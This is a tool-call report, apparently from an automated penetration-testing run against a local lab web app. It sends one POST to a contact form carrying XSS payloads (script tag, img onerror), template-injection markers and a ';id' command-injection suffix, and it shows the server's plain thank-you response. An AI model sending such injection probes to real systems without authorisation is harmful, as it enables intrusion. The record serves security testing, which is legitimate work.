# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: contact_xss_ssti_probe
- **Call ID**: 3Kv6BFMzDkcblkRPm8Knmr2Nfak

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: name=<script>alert(1)</script>{{7*7}};id&email=test@test.com&message="><img src=x onerror=alert(1)>{{7*7}}${7*7};id
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32883/contact.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32883/contact.php)
[info] request packet (431 bytes):
POST /contact.php HTTP/1.1
Host: 127.0.0.1:32883
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 179

name=%3Cscript%3Ealert%281%29%3C%2Fscript%3E%7B%7B7%2A7%7D%7D%3Bid&email=test%40test.com&message=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E%7B%7B7%2A7%7D%7D%24%7B7%2A7%7D%3Bid
[info] remote 127.0.0.1:32883 is open
[info] dns: 281ns, connect: 286.345µs, server: 1.891668ms, total: 2.749085ms
[info] response: HTTP/1.1 200 OK (body size: 782)
[info] request packet [size:431] saved to /home/djx/yakit-projects/temp/http-request-1495323514.txt
[info] response packet [size:959] saved to /home/djx/yakit-projects/temp/http-response-2097322160.txt
[info] response packet (959 bytes):
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Tue, 15 Dec 2026 15:59:17 GMT
Content-Type: text/html; charset=UTF-8
Connection: keep-alive
X-Powered-By: PHP/7.4.33
Content-Length: 770

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Contact</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="sidebar">
        <div class="logo">
            <img src="images/logo.png" width="120" height="100">
        </div>
        <ul>
            <li><a href="/home.php">Home</a></li>
            <li><a href="/about.php">About</a></li>
            <li><a href="/contact.php">Contact</a></li>
            <li><a href="/login.php">Login</a></li>
        </ul>
    </div>
    <div class="content">
        <h1>Contact Us</h1>
        <p>Thanks for contacting us, we will be in touch with you shortly.</p>    </div>
</body>
</html>


``````````

## STDERR

(empty)
